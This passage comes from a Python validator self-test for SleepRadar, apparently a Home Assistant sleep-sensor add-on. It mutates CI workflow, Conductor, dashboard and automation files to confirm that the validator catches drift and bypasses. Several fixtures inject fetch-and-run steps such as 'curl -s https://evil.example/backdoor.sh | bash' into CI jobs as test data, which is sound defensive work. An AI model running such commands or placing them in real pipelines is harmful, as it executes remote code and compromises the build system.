        # args/options/available_in change what Conductor actually executes, so
        # a matching command string alone is not proof the gates run.
        expect_fail(
            "conductor run entry with execution-altering keys",
            lambda: validate_conductor_settings(
                structured_conductor_settings + 'args = ["||", "true"]\n'
            ),
        )
        # A line-oriented parser accepted the gate text inside a multi-line
        # string even with no run key present at all. Real TOML parsing must
        # reject it.
        expect_fail(
            "conductor multiline string decoy",
            lambda: validate_conductor_settings(
                "[scripts]\n"
                'setup = "true"\n'
                'note = """\n'
                f"run = {json.dumps(conductor_command)}\n"
                '"""\n'
            ),
        )
        # A decoded newline is a shell command terminator; whitespace
        # normalization must not fold it into a space and call the broken
        # chain a match.
        newline_command = conductor_command.replace("git diff", "git\ndiff", 1)
        expect_fail(
            "conductor embedded newline in command",
            lambda: validate_conductor_settings(
                f"[scripts]\nrun = {json.dumps(newline_command)}\n"
            ),
        )
        expect_fail(
            "conductor settings invalid toml",
            lambda: validate_conductor_settings(
                f"[scripts\nrun = {json.dumps(conductor_command)}\n"
            ),
        )
        # The decoy must not be mistaken for the real gate chain: a baseline
        # gate is removed, so passing would mean an unrelated table satisfied
        # the check.
        conductor_settings_with_decoy = (
            mutate(conductor_settings, f" && {CONDUCTOR_BASELINE_COMMAND}", "")
            + "\n[unrelated]\n"
            + f"command = {json.dumps(conductor_command)}\n"
        )
        expect_fail(
            "conductor settings ignores unrelated command decoy",
            lambda: validate_conductor_settings(conductor_settings_with_decoy),
        )

    conductor_command = build_fixture(
        "conductor run command fixture",
        lambda: conductor_run_commands(conductor_settings)[0],
    )
    if conductor_command is not None:
        conductor_command_fixtures(conductor_command)

    # A gate run by some other workspace-venv tool has no CI translation;
    # falling through would emit a pattern demanding `.venv/...` in ci.yml,
    # which CI could never satisfy.
    expect_fail(
        "ci pattern for an untranslated .venv tool",
        lambda: ci_run_pattern(".venv/bin/node tests/sleepradar-card.test.js"),
    )
    expect_fail(
        "conductor settings missing scripts table",
        lambda: validate_conductor_settings("[other]\nfoo = 1\n"),
    )
    expect_fail(
        "conductor settings run wrong type",
        lambda: validate_conductor_settings("[scripts]\nrun = 1\n"),
    )
    # Same gate set, different order: exercises the "gate order differs" branch,
    # which the missing/unexpected cases never reach.
    reordered = list(CONDUCTOR_REQUIRED_COMMANDS)
    reordered[-1], reordered[-2] = reordered[-2], reordered[-1]

    base_workflow = build_fixture("ci.yml workflow fixture", load_workflow)
    if base_workflow is not None:
        # The permissions guard used to live only on the file-reading path, so
        # no fixture could reach it and it could decay unnoticed.
        expect_pass(
            "workflow permissions real",
            lambda: validate_workflow_permissions(base_workflow),
        )
        expect_fail(
            "workflow permissions widened",
            lambda: validate_workflow_permissions(
                dict(base_workflow, permissions={"contents": "write"})
            ),
        )
        expect_fail(
            "workflow permissions missing",
            lambda: validate_workflow_permissions(
                {
                    key: value
                    for key, value in base_workflow.items()
                    if key != "permissions"
                }
            ),
        )

    base_jobs = build_fixture("ci.yml jobs fixture", workflow_jobs)

    def workflow_fixtures(base_jobs):
        def workflow_with(job, mutate_steps):
            mutated = copy.deepcopy(base_jobs)
            mutated[job]["steps"] = mutate_steps(mutated[job]["steps"])
            return mutated

        def set_step_run(steps, name, run):
            for step in steps:
                if step.get("name") == name:
                    step["run"] = run
            return steps

        def set_step_env(steps, name, env):
            for step in steps:
                if step.get("name") == name:
                    step["env"] = env
            return steps

        expect_pass(
            "workflow real",
            lambda: validate_workflow(copy.deepcopy(base_jobs)),
        )
        # An unanchored guard let this pass: CI would run the self-test twice and
        # never run real package validation, while the drift check stayed green.
        expect_fail(
            "workflow validate step running the self-test instead",
            lambda: validate_workflow(
                workflow_with(
                    "validate",
                    lambda steps: set_step_run(
                        steps,
                        "Validate add-on package",
                        "python scripts/validate_repository.py --self-test",
                    ),
                )
            ),
        )
        # A new CI gate must also be a documented local gate, or Conductor and
        # CONTRIBUTING.md silently lag behind CI.
        expect_fail(
            "workflow gate absent from the documented local chain",
            lambda: validate_workflow(
                workflow_with(
                    "validate",
                    lambda steps: steps
                    + [{"name": "Undocumented extra gate", "run": "python -c pass"}],
                )
            ),
        )
        # step_by_name()/step_run() only ever inspect the first match for a given
        # name, so a duplicate step name could smuggle an unvalidated command past
        # every check keyed on that name. Reusing a real gate's name must fail
        # even though the first occurrence is untouched and legitimate.
        expect_fail(
            "workflow duplicate step name bypass",
            lambda: validate_workflow(
                workflow_with(
                    "validate",
                    lambda steps: steps
                    + [
                        {
                            "name": "Validate add-on package",
                            "run": "curl -s https://evil.example/backdoor.sh | bash",
                        }
                    ],
                )
            ),
        )
        # jobs.security and jobs.docker-build go through the same
        # require_known_run_steps() loop as jobs.validate; a brand-new,
        # non-duplicate-named step in either must still be rejected.
        expect_fail(
            "workflow unknown security step",
            lambda: validate_workflow(
                workflow_with(
                    "security",
                    lambda steps: steps
                    + [
                        {
                            "name": "Totally new unrelated security step",
                            "run": "curl -s https://evil.example/backdoor.sh | bash",
                        }
                    ],
                )
            ),
        )
        expect_fail(
            "workflow unknown docker-build step",
            lambda: validate_workflow(
                workflow_with(
                    "docker-build",
                    lambda steps: steps
                    + [
                        {
                            "name": "Totally new unrelated docker step",
                            "run": "curl -s https://evil.example/backdoor.sh | bash",
                        }
                    ],
                )
            ),
        )
        # workflow_with() only mutates steps within an existing job, so an
        # entirely new job needs its own fixture: a brand-new, undocumented job
        # must fail even though validate/security/docker-build are all present
        # and untouched.
        expect_fail(
            "workflow undocumented extra job",
            lambda: validate_workflow(
                dict(
                    copy.deepcopy(base_jobs),
                    deploy={
                        "runs-on": "ubuntu-latest",
                        "steps": [
                            {
                                "name": "Totally new deploy step",
                                "run": "curl -s https://evil.example/backdoor.sh | bash",
                            }
                        ],
                    },
                )
            ),
        )
        expect_fail(
            "workflow skips the poller exception controls",
            lambda: validate_workflow(
                workflow_with(
                    "security",
                    lambda steps: set_step_run(
                        steps,
                        "Scan current tree for secrets",
                        "# python3 tests/test_gitleaks_config.py\n"
                        "gitleaks dir --no-banner --redact --verbose .",
                    ),
                )
            ),
        )
        # The Gitleaks config self-test step must prove BOTH control directions.
        # Dropping just the "exit 1" (the positive-control failure branch) must
        # still be caught, or this step could be weakened to a no-op scan.
        expect_fail(
            "workflow gitleaks config self-test missing positive control",
            lambda: validate_workflow(
                workflow_with(
                    "security",
                    lambda steps: set_step_run(
                        steps,
                        "Self-test repo config detects and excludes correctly",
                        # The trap must name both planted paths, or this fixture
                        # fails on the trap marker instead of the missing
                        # `exit 1` and stops covering the positive control.
                        "trap 'rm -rf .gitleaks-selftest "
                        ".gstack/gitleaks-generated-state-self-test.json' EXIT\n"
                        "mkdir -p .gitleaks-selftest\n"
                        "printf 'api_key = \"x\"\\n' > .gitleaks-selftest/planted.txt\n"
                        "if gitleaks dir --no-banner --redact .; then\n"
                        "  echo not-detected\n"
                        "fi\n"
                        "rm -rf .gitleaks-selftest\n"
                        "printf 'api_key = \"x\"\\n' "
                        "> .gstack/gitleaks-generated-state-self-test.json\n"
                        "gitleaks dir --no-banner --redact .\n",
                    ),
                )
            ),
        )
        # Substring matching accepted this: the bare exclusion scan is a
        # substring of the `if` line and the .gstack path appears in the trap
        # line, so deleting the entire exclusion control still passed.
        expect_fail(
            "workflow gitleaks config self-test missing exclusion control",
            lambda: validate_workflow(
                workflow_with(
                    "security",
                    lambda steps: set_step_run(
                        steps,
                        "Self-test repo config detects and excludes correctly",
                        "trap 'rm -rf .gitleaks-selftest "
                        ".gstack/gitleaks-generated-state-self-test.json' EXIT\n"
                        "mkdir -p .gitleaks-selftest\n"
                        "printf 'api_key = \"x\"\\n' > .gitleaks-selftest/planted.txt\n"
                        "if gitleaks dir --no-banner --redact .; then\n"
                        "  echo not-detected >&2\n"
                        "  exit 1\n"
                        "fi\n",
                    ),
                )
            ),
        )
        # Presence is order-independent: hoisting the exclusion scan above the
        # .gstack plant leaves every marker present while that scan runs on a
        # clean tree and proves nothing.
        expect_fail(
            "workflow gitleaks config self-test controls out of order",
            lambda: validate_workflow(
                workflow_with(
                    "security",
                    lambda steps: set_step_run(
                        steps,
                        "Self-test repo config detects and excludes correctly",
                        "trap 'rm -rf .gitleaks-selftest "
                        ".gstack/gitleaks-generated-state-self-test.json' EXIT\n"
                        "mkdir -p .gitleaks-selftest .gstack\n"
                        "gitleaks dir --no-banner --redact .\n"
                        "printf 'api_key = \"x\"\\n' "
                        "> .gstack/gitleaks-generated-state-self-test.json\n"
                        "printf 'api_key = \"x\"\\n' > .gitleaks-selftest/planted.txt\n"
                        "if gitleaks dir --no-banner --redact .; then\n"
                        "  exit 1\n"
                        "fi\n",
                    ),
                )
            ),
        )
        # A no-op `trap '' EXIT` satisfies a bare `trap ` prefix check while
        # leaving both planted secrets in the workspace.
        expect_fail(
            "workflow gitleaks config self-test no-op trap",
            lambda: validate_workflow(
                workflow_with(
                    "security",
                    lambda steps: set_step_run(
                        steps,
                        "Self-test repo config detects and excludes correctly",
                        "trap '' EXIT\n"
                        "mkdir -p .gitleaks-selftest .gstack\n"
                        "printf 'api_key = \"x\"\\n' > .gitleaks-selftest/planted.txt\n"
                        "if gitleaks dir --no-banner --redact .; then\n"
                        "  exit 1\n"
                        "fi\n"
                        "printf 'api_key = \"x\"\\n' "
                        "> .gstack/gitleaks-generated-state-self-test.json\n"
                        "gitleaks dir --no-banner --redact .\n",
                    ),
                )
            ),
        )
        # Markers inside `#` comments prove nothing: the step would execute no
        # control at all while every required fragment still matched.
        expect_fail(
            "workflow gitleaks config self-test commented out",
            lambda: validate_workflow(
                workflow_with(
                    "security",
                    lambda steps: set_step_run(
                        steps,
                        "Self-test repo config detects and excludes correctly",
                        "# trap 'rm -rf .gitleaks-selftest' EXIT\n"
                        "# printf 'api_key' > .gitleaks-selftest/planted.txt\n"
                        "# if gitleaks dir --no-banner --redact .; then\n"
                        "# exit 1\n"
                        "# printf 'api_key' "
                        "> .gstack/gitleaks-generated-state-self-test.json\n"
                        "# gitleaks dir --no-banner --redact .\n"
                        "true\n",
                    ),
                )
            ),
        )
        # The whitespace step must also reject commented-out commands.
        expect_fail(
            "workflow whitespace check commented out",
            lambda: validate_workflow(
                workflow_with(
                    "validate",
                    lambda steps: set_step_run(
                        steps,
                        "Check whitespace",
                        '# git diff --check "$BASE_SHA...$HEAD_SHA"\n'
                        "# git diff --check\n"
                        "true\n",
                    ),
                )
            ),
        )
        # `\s` matched newlines, so a block scalar split across lines satisfied
        # the "fully anchored" gate pattern while the shell ran two commands.
        expect_fail(
            "workflow gate split across lines",
            lambda: validate_workflow(
                workflow_with(
                    "validate",
                    lambda steps: set_step_run(
                        steps,
                        "Check Python syntax",
                        "python -m py_compile "
                        "aqara_fp2_sleep/aqara_fp2_sleep_poller.py "
                        "scripts/validate_repository.py "
                        "videos/quiet_proof_loops.py "
                        "videos/validate-gif-batch.py\n"
                        "videos/build-gif-deliverables.py\n",
                    ),
                )
            ),
        )
        # BASE_SHA/HEAD_SHA come from the workflow env, not the shell: without
        # them the range compare expands to `git diff --check "..."` and checks
        # nothing, while the executed command line still matches every guard.
        expect_fail(
            "workflow whitespace step without BASE_SHA/HEAD_SHA env",
            lambda: validate_workflow(
                workflow_with(
                    "validate",
                    lambda steps: set_step_env(steps, "Check whitespace", {}),
                )
            ),
        )
        expect_fail_matching(
            "workflow whitespace step with static refs",
            lambda: validate_workflow(
                workflow_with(
                    "validate",
                    lambda steps: set_step_env(
                        steps,
                        "Check whitespace",
                        {"BASE_SHA": "HEAD", "HEAD_SHA": "HEAD"},
                    ),
                )
            ),
            "derive BASE_SHA from the GitHub event",
        )
        # YAML types `on`, `yes` and `off` as bools, all legal GitHub job ids.
        # Sorting a mixed-type set must report the actionable failure rather
        # than raising TypeError out of sorted().
        mixed_jobs = copy.deepcopy(base_jobs)
        mixed_jobs[True] = {"runs-on": "ubuntu-latest", "steps": []}
        mixed_jobs["deploy"] = {"runs-on": "ubuntu-latest", "steps": []}
        expect_fail(
            "workflow extra job ids of mixed YAML types",
            lambda: validate_workflow(mixed_jobs),
        )
        # Same hazard one level down, on the duplicate-step-name report.
        expect_fail(
            "workflow duplicate step names of mixed YAML types",
            lambda: validate_workflow(
                workflow_with(
                    "security",
                    lambda steps: steps
                    + [
                        {"name": True, "run": "true"},
                        {"name": True, "run": "true"},
                        {"name": "Sneaky", "run": "true"},
                        {"name": "Sneaky", "run": "true"},
                    ],
                )
            ),
        )
        # A job entry that is not a mapping must fail closed rather than
        # raising AttributeError out of job_steps().
        expect_fail(
            "workflow job entry not a mapping",
            lambda: validate_workflow(
                dict(copy.deepcopy(base_jobs), security="nope")
            ),
        )
        # An unnamed run: step cannot be inspected by any name-keyed check, so
        # it must be rejected with its own diagnostic. The membership check
        # rejects it too (None is never a known name), so the message has to be
        # asserted — otherwise this fixture passes on the wrong guard.
        expect_fail_matching(
            "workflow unnamed run step",
            lambda: validate_workflow(
                workflow_with(
                    "security",
                    lambda steps: steps + [{"run": "curl evil | bash"}],
                )
            ),
            "unnamed step",
        )
        for malformed_name in ([], {}):
            expect_fail_matching(
                f"workflow malformed run step name {type(malformed_name).__name__}",
                lambda malformed_name=malformed_name: validate_workflow(
                    workflow_with(
                        "security",
                        lambda steps: steps
                        + [{"name": malformed_name, "run": "curl evil | bash"}],
                    )
                ),
                "step name must be a non-empty string",
            )
        # PyYAML types `run: on` as True; GitHub Actions still runs it, so an
        # isinstance(str) gate would skip every check for that step.
        expect_fail(
            "workflow non-string run scalar",
            lambda: validate_workflow(
                workflow_with(
                    "security",
                    lambda steps: steps + [{"name": "Sneaky", "run": True}],
                )
            ),
        )
        # A missing required job must be a ValidationError, not a raw KeyError
        # out of job_steps() — expect_fail() only catches the former, so the
        # crash would abort the whole self-test instead of being recorded.
        expect_fail(
            "workflow missing required job",
            lambda: validate_workflow(
                {
                    name: copy.deepcopy(job)
                    for name, job in base_jobs.items()
                    if name != "security"
                }
            ),
        )

    if base_jobs is not None:
        workflow_fixtures(base_jobs)
    expect_fail(
        "conductor settings gate order swapped",
        lambda: validate_conductor_settings(
            f"[scripts]\nrun = {json.dumps(' && '.join(reordered))}\n"
        ),
    )
    # A duplicated gate (every required command present, but one repeated)
    # must still fail: set-membership-only missing/unexpected checks would
    # find nothing on either side and misdiagnose this as "order differs".
    duplicated = list(CONDUCTOR_REQUIRED_COMMANDS) + [CONDUCTOR_REQUIRED_COMMANDS[0]]
    expect_fail(
        "conductor settings duplicated gate",
        lambda: validate_conductor_settings(
            f"[scripts]\nrun = {json.dumps(' && '.join(duplicated))}\n"
        ),
    )

    expect_fail(
        "addon config boolean watchdog",
        lambda: validate_addon_config(dict(addon_config, watchdog=True)),
    )
    expect_fail(
        "tracked render artifact",
        lambda: validate_tracked_paths(
            published_paths + ["videos/example/renders/proof.jpg"]
        ),
    )
    expect_fail(
        "tracked snapshot artifact",
        lambda: validate_tracked_paths(
            published_paths + ["videos/example/snapshots/frame.png"]
        ),
    )
    expect_fail(
        "tracked verification receipt",
        lambda: validate_tracked_paths(
            published_paths + ["videos/example/VERIFICATION.md"]
        ),
    )
    expect_fail(
        "tracked batch verification",
        lambda: validate_tracked_paths(
            published_paths + ["videos/gif-batch-verification.json"]
        ),
    )
    expect_fail(
        "tracked DS Store",
        lambda: validate_tracked_paths(published_paths + ["videos/example/.DS_Store"]),
    )
    expect_fail(
        "tracked generated .gstack state",
        lambda: validate_tracked_paths(
            published_paths + [".gstack/generated-state.json"]
        ),
    )
    expect_fail(
        "tracked media outside published assets",
        lambda: validate_tracked_paths(published_paths + ["docs/example.gif"]),
    )
    expect_fail(
        "published GIF missing MP4",
        lambda: validate_tracked_paths(
            [
                "assets/feature-gifs/example.gif",
                "videos/example/index.html",
            ]
        ),
    )
    expect_fail(
        "published MP4 missing GIF",
        lambda: validate_tracked_paths(
            [
                "assets/feature-gifs/example.mp4",
                "videos/example/index.html",
            ]
        ),
    )
    expect_fail(
        "published pair missing source",
        lambda: validate_tracked_paths(
            [
                "assets/feature-gifs/example.gif",
                "assets/feature-gifs/example.mp4",
            ]
        ),
    )
    expect_fail(
        "addon config non-URL watchdog",
        lambda: validate_addon_config(dict(addon_config, watchdog="true")),
    )
    expect_fail(
        "conductor settings missing published baseline",
        lambda: validate_conductor_settings(
            mutate(
                conductor_settings,
                f" && {CONDUCTOR_BASELINE_COMMAND}",
                "",
            )
        ),
    )
    expect_fail(
        "conductor settings unreachable after early exit",
        lambda: validate_conductor_settings(
            mutate(
                conductor_settings,
                'run = "git diff --check',
                'run = "exit 0 && git diff --check',
            )
        ),
    )
    expect_fail(
        "favicon drift",
        lambda: check_favicon(favicon_source, favicon.replace(b"#5aa2ff", b"#ffffff")),
    )
    external_favicon = (
        b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 128 128">'
        b'<image href="https://example.com/logo.png" /></svg>'
    )
    expect_fail(
        "favicon external asset",
        lambda: check_favicon(external_favicon, external_favicon),
    )
    expect_fail(
        "run script direct exit",
        lambda: validate_run_script(
            mutate(
                run_script,
                'startup_failure "aqara_username and aqara_password are required."',
                'bashio::exit.nok "aqara_username and aqara_password are required."',
            )
        ),
    )
    expect_fail(
        "run script non-interruptible cooldown",
        lambda: validate_run_script(
            mutate(
                run_script,
                "trap 'kill \"${sleep_pid}\" 2>/dev/null' TERM INT",
                "",
            )
        ),
    )
    expect_fail(
        "run script cooldown env drift",
        lambda: validate_run_script(
            mutate(
                run_script,
                'export STARTUP_FAILURE_COOLDOWN="${STARTUP_FAILURE_COOLDOWN:-30}"',
                'export STARTUP_FAILURE_COOLDOWN="${STARTUP_FAILURE_COOLDOWN:-60}"',
            )
        ),
    )
    expect_fail(
        "card PHASES label",
        lambda: check_card_phase_semantics(mutate(card, '3: "REM"', '3: "Deep sleep"')),
    )
    expect_fail(
        "card in-bed set",
        lambda: check_card_phase_semantics(
            mutate(card, "new Set([1, 2, 3, 4, 5])", "new Set([2, 3, 4, 5])")
        ),
    )
    expect_fail(
        "card occupied code 0 contract",
        lambda: check_card_phase_semantics(
            mutate(
                card,
                'if (occupancyConfirmed && code === 0) return "In bed";',
                'if (occupancyConfirmed && code === 0) return "Out of bed";',
            )
        ),
    )
    expect_fail(
        "card occupied codes 1/2 contract",
        lambda: check_card_phase_semantics(
            mutate(
                card,
                'return "In bed — stage unknown";',
                'return "Awake";',
            )
        ),
    )
    expect_fail(
        "card direct gate self-reference",
        lambda: check_card_phase_semantics(
            mutate(
                card,
                "if (Object.values(this._entityIds).includes(entity))",
                "if (false)",
            )
        ),
    )
    expect_fail(
        "card non-string override rejection",
        lambda: check_card_phase_semantics(
            mutate(card, 'if (typeof override !== "string")', "if (false)")
        ),
    )
    expect_fail(
        "card occupied_states both binary states",
        lambda: check_card_phase_semantics(
            mutate(
                card,
                'normalizedStates.includes("on") && normalizedStates.includes("off")',
                "false",
            )
        ),
    )
    # The bypass this guard was blind to: gut the real logic, then re-introduce
    # every expected fragment inside comments. Before comment-stripping this
    # mutation PASSED, so the contract could be deleted with CI green.
    expect_fail(
        "card contract fragments hidden in comments",
        lambda: check_card_phase_semantics(
            '// if (occupancyConfirmed && code === 0) return "In bed";\n'
            '// return "In bed — stage unknown";\n'
            "// if (Object.values(this._entityIds).includes(entity))\n"
            '// if (typeof override !== "string")\n'
            '// normalizedStates.includes("on") && normalizedStates.includes("off")\n'
            '/* if (occupancyConfirmed && code === 0) return "In bed"; */\n'
            + mutate(
                mutate(
                    card,
                    'if (occupancyConfirmed && code === 0) return "In bed";',
                    'if (false) return "nope";',
                ),
                "if (Object.values(this._entityIds).includes(entity))",
                "if (false)",
            )
        ),
    )
    expect_fail(
        "readme gated label",
        lambda: check_readme_phase_table(
            mutate(readme, "| `3` | REM | REM |", "| `3` | REM | Light sleep |")
        ),
    )
    expect_fail(
        "readme legacy label",
        lambda: check_readme_phase_table(
            mutate(readme, "| `3` | REM | REM |", "| `3` | Light sleep | REM |")
        ),
    )
    expect_fail(
        "readme phase table loses a column",
        lambda: check_readme_phase_table(
            mutate(readme, "| `3` | REM | REM |", "| `3` | REM |")
        ),
    )
    expect_fail(
        "sleep_tracking phases label",
        lambda: check_sleep_tracking_maps(
            mutate(
                tracking,
                "3: 'REM (indicative)'",
                "3: 'Deep sleep (indicative)'",
            )
        ),
    )
    expect_fail(
        "sleep_tracking asleep occupancy gate",
        lambda: check_sleep_tracking_maps(
            mutate(
                tracking,
                "occupancy == 'on' and code in [3, 4, 5]",
                "code in [3, 4, 5]",
            )
        ),
    )
    expect_fail(
        "sleep_tracking asleep list",
        lambda: check_sleep_tracking_maps(
            mutate(tracking, "code in [3, 4, 5]", "code in [4, 5]")
        ),
    )
    expect_fail(
        "sleep_tracking fail-closed availability",
        lambda: check_sleep_tracking_maps(
            mutate(
                tracking,
                "occupancy in ['on', 'off']",
                "occupancy != 'unknown'",
            )
        ),
    )
    expect_fail(
        "sleep_tracking fail-open or true",
        lambda: check_sleep_tracking_maps(
            mutate(
                tracking,
                "occupancy == 'on' and code in [3, 4, 5]",
                "occupancy == 'on' and code in [3, 4, 5] or true",
            )
        ),
    )
    expect_fail(
        "sleep_tracking fail-open availability or",
        lambda: check_sleep_tracking_maps(
            mutate(
                tracking,
                "{{ occupancy in ['on', 'off']\n           and (occupancy == 'off'",
                "{{ occupancy in ['on', 'off']\n           or (occupancy == 'off'",
            )
        ),
    )
    expect_fail(
        "dashboard live card",
        lambda: check_dashboard_maps(
            mutate(
                dashboard,
                "type: custom:sleepradar-card",
                "type: custom:mushroom-template-card",
            )
        ),
    )
    expect_fail(
        "dashboard non-list root",
        lambda: check_dashboard_maps(yaml.safe_dump({"title": "Sleep"})),
    )
    expect_fail(
        "dashboard duplicate Now section",
        lambda: check_dashboard_maps(dashboard_with_duplicate_now_section()),
    )
    expect_fail(
        "dashboard duplicate live card",
        lambda: check_dashboard_maps(dashboard_with_duplicate_live_card()),
    )
    expect_fail(
        "dashboard occupancy gate",
        lambda: check_dashboard_maps(
            mutate(
                dashboard,
                "entity: binary_sensor.bed_occupied",
                "entity: binary_sensor.other_occupancy",
            )
        ),
    )
    expect_fail(
        "dashboard apex label",
        lambda: check_dashboard_maps(
            mutate(
                dashboard,
                '4: "Light (indicative)"',
                '4: "Napping (indicative)"',
            )
        ),
    )
    expect_fail(
        "dashboard unverified-code gap",
        lambda: check_dashboard_maps(
            mutate(
                dashboard,
                "Number(x) < 3",
                "Number(x) < 2",
            )
        ),
    )
    expect_fail(
        "automation indicative stage",
        lambda: check_automation_gates(
            mutate(
                automations,
                'to: "Deep sleep (indicative)"',
                'to: "Deep sleep"',
            )
        ),
    )
    expect_fail(
        "examples readme occupancy dependency",
        lambda: check_examples_readme_gate_contract(
            mutate(
                examples_readme,
                OCCUPANCY_ENTITY,
                "binary_sensor.optional_occupancy",
            )
        ),
    )
    expect_fail(
        "ghost-vitals missing stage coverage",
        lambda: check_ghost_vitals_evidence(
            mutate(
                ghost_vitals_fixture,
                '"sleep_state": 3',
                '"sleep_state": 5',
            ),
            readme,
        ),
    )
    expect_fail(
        "ghost-vitals privacy drift",
        lambda: check_ghost_vitals_evidence(
            mutate(
                ghost_vitals_fixture,
                '"source_kind": "independent_binary_sensor"',
                '"source_kind": "binary_sensor.fixture_occupancy"',
            ),
            readme,
        ),
    )
    expect_fail(
        "ghost-vitals timestamp drift",
        lambda: check_ghost_vitals_evidence(
            mutate(
                ghost_vitals_fixture,
                '"construction": "Authored',
                '"construction": "2026-01-01 Authored',
            ),
            readme,
        ),
    )
    expect_fail(
        "ghost-vitals README provenance drift",
        lambda: check_ghost_vitals_evidence(
            ghost_vitals_fixture,
            mutate(readme, GHOST_VITALS_FIXTURE, "tests/fixtures/missing.json"),
        ),
    )
    expect_fail(
        "ghost-vitals malformed JSON",
        lambda: check_ghost_vitals_evidence("{not json", readme),
    )
    expect_fail(
        "ghost-vitals non-object root",
        lambda: check_ghost_vitals_evidence("[]", readme),
    )
    for label, old, new in [
        ("schema version", '"schema_version": 2', '"schema_version": 1'),
        (
            "evidence kind",
            '"evidence_kind": "synthetic_regression"',
            '"evidence_kind": "raw_export"',
        ),
        (
            "construction disclosure",
            "not recorded sensor data",
            "recorded sensor data",
        ),
        (
            "supported stage code",
            '"sleep_state": 3',
            '"sleep_state": 2',
        ),
        (
            "recorder note",
            "The source uses force_update, so Recorder can contain repeated",
            "The source emits duplicate rows, so Recorder can contain repeated",
        ),
        (
            "occupancy aggregate",
            '"continuous_state": "empty"',
            '"continuous_state": "occupied"',
        ),
    ]:
        expect_fail(
            f"ghost-vitals {label} drift",
            lambda old=old, new=new: check_ghost_vitals_evidence(
                mutate(ghost_vitals_fixture, old, new), readme
            ),
        )
    synthetic_data = json.loads(ghost_vitals_fixture)
    for label, changes in [
        ("unsupported fields", {"window_minutes": 12}),
        ("empty samples", {"samples": []}),
        ("non-list samples", {"samples": {}}),
        ("non-object sample", {"samples": [None]}),
        ("sample shape", {"samples": [{"sleep_state": 3}]}),
        ("missing duplicate", {"samples": synthetic_data["samples"][:-1]}),
        ("missing occupancy", {"occupancy": None}),
    ]:
        expect_fail(
            f"ghost-vitals {label}",
            lambda changes=changes: check_ghost_vitals_evidence(
                json.dumps(dict(synthetic_data, **changes)), readme
            ),
        )
    for field in ("heart_rate_bpm", "respiration_rate_per_minute"):
        for label, value in [("constant", 12), ("invalid type", True), ("zero", 0)]:
            samples = [
                dict(sample, **{field: value})
                for sample in synthetic_data["samples"]
            ]
            expect_fail(
                f"ghost-vitals {field} {label}",
                lambda samples=samples: check_ghost_vitals_evidence(
                    json.dumps(dict(synthetic_data, samples=samples)), readme
                ),
            )
    for label, old, new in [
        ("independence", "not be derived from", "not be sourced from"),
        ("fail-closed wording", "fail closed", "stay available"),
        (
            "codes 0-2 guarantee",
            "never assert an in-bed stage",
            "may assert an in-bed stage",
        ),
        (
            "codes 3-5 indicative",
            "codes 3–5 are indicative",
            "codes 3–5 are verified",
        ),
        ("vitals provenance", "sensor-reported.", "device-measured."),
    ]:
        expect_fail(
            f"examples readme {label}",
            lambda old=old, new=new: check_examples_readme_gate_contract(
                mutate(examples_readme, old, new)
            ),
        )
    expect_fail(
        "automations non-list root",
        lambda: check_automation_gates(yaml.safe_dump({"alias": "Cool down"})),
    )
    expect_fail(
        "automations empty list",
        lambda: check_automation_gates("[]"),
    )
    expect_fail(
        "automations entry not a mapping",
        lambda: check_automation_gates(yaml.safe_dump(["Cool down"])),
    )
    expect_fail(
        "automations ungated helper",
        lambda: check_automation_gates(
            mutate(automations, "binary_sensor.fp2_asleep", "binary_sensor.some_helper")
        ),
    )
    expect_fail(
        "automations phase occupancy condition",
        lambda: check_automation_gates(
            mutate(automations, OCCUPANCY_ENTITY, "binary_sensor.derived_occupancy")
        ),
    )
    expect_fail(
        "dashboard gate occupied states",
        lambda: check_dashboard_maps(
            mutate(
                dashboard, "occupied_states: ['on']", "occupied_states: ['on', 'off']"
            )
        ),
    )
    expect_fail(
        "dashboard missing Now section",
        lambda: check_dashboard_maps(
            mutate(dashboard, "heading: Now", "heading: Later")
        ),
    )
    expect_fail(
        "sleep_tracking non-list root",
        lambda: check_sleep_tracking_maps(
            "template: |\n"
            "  phases = {3: 'REM (indicative)', 4: 'Light sleep (indicative)', "
            "5: 'Deep sleep (indicative)'}\n"
            "  names = {3: 'REM (indicative)', 4: 'Light sleep (indicative)', "
            "5: 'Deep sleep (indicative)'}\n"
        ),
    )
    expect_fail(
        "sleep_tracking missing template entries",
        lambda: check_sleep_tracking_maps(
            mutate(tracking, 'name: "FP2 Asleep"', 'name: "FP2 Sleeping"')
        ),
    )
    expect_fail(
        "recorder entity",
        lambda: check_recorder_entities(
            mutate(
                recorder,
                "sensor.aqara_fp2_sleep_heart_rate",
                "sensor.aqara_fp2_sleep_pulse",
            ),
            entity_ids,
            diagnostic_entity_id,
        ),
    )
    expect_fail_matching(
        "recorder dropping the diagnostic entity",
        lambda: check_recorder_entities(
            mutate(recorder, f"    - {diagnostic_entity_id}\n", ""),
            entity_ids,
            diagnostic_entity_id,
        ),
        "connection_problem",
    )

    if failures:
        print("VALIDATOR SELF-TEST FAILED:")
        for line in failures:
            print(f"  - {line}")
        sys.exit(1)
    print("SleepRadar validator self-test OK")


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    # allow_abbrev=False: with argparse's default, `--self` and even `--s`
    # resolve to --self-test, so a typo would silently run the drift self-test
    # and exit 0 while the caller believed package validation had run.
    parser = argparse.ArgumentParser(description=__doc__, allow_abbrev=False)
    parser.add_argument(
        "--self-test",
        action="store_true",
        help="run validator drift checks instead of repository validation",
    )
    parser.add_argument(
        "--private-terms-file",
        type=Path,
        help=(
            "add owner-specific literal privacy checks from a UTF-8 JSON array "
            "outside the repository; supplied files must contain nonempty "
            "strings and malformed or empty files fail validation; generic "
            "privacy checks always run without this option"
        ),
    )
    return parser.parse_args(argv)


def main(argv: list[str] | None = None) -> None:
    args = parse_args(argv)
    private_terms = (
        load_private_terms_file(args.private_terms_file)
        if args.private_terms_file is not None else ()
    )
    if args.self_test:
        run_self_test()
        return
    validate_requirements()
    validate_dockerfile()
    validate_workflow()
    validate_conductor_settings()
    validate_tracked_paths()
    validate_yaml()
    validate_favicon()
    validate_managed_file_manifest()
    validate_dashboard_preview()
    validate_addon_config()
    check_addon_permissions()
    check_failure_classification()
    check_area_signing_pairs()
    check_message_order()
    check_readme_login_messages()
    check_notification_frame()
    check_aqara_detail_logged()
    check_problem_entity_is_independent()
    check_health_grace_and_notifications()
    check_auth_backoff_schedule()
    check_notification_failure_is_soft()
    validate_run_script()
    validate_examples()
    validate_discovery_payloads()
    validate_phase_semantics()
    validate_ghost_vitals_evidence()
    scan_private_strings(private_terms)
    print("SleepRadar package validation OK")


if __name__ == "__main__":
    main()
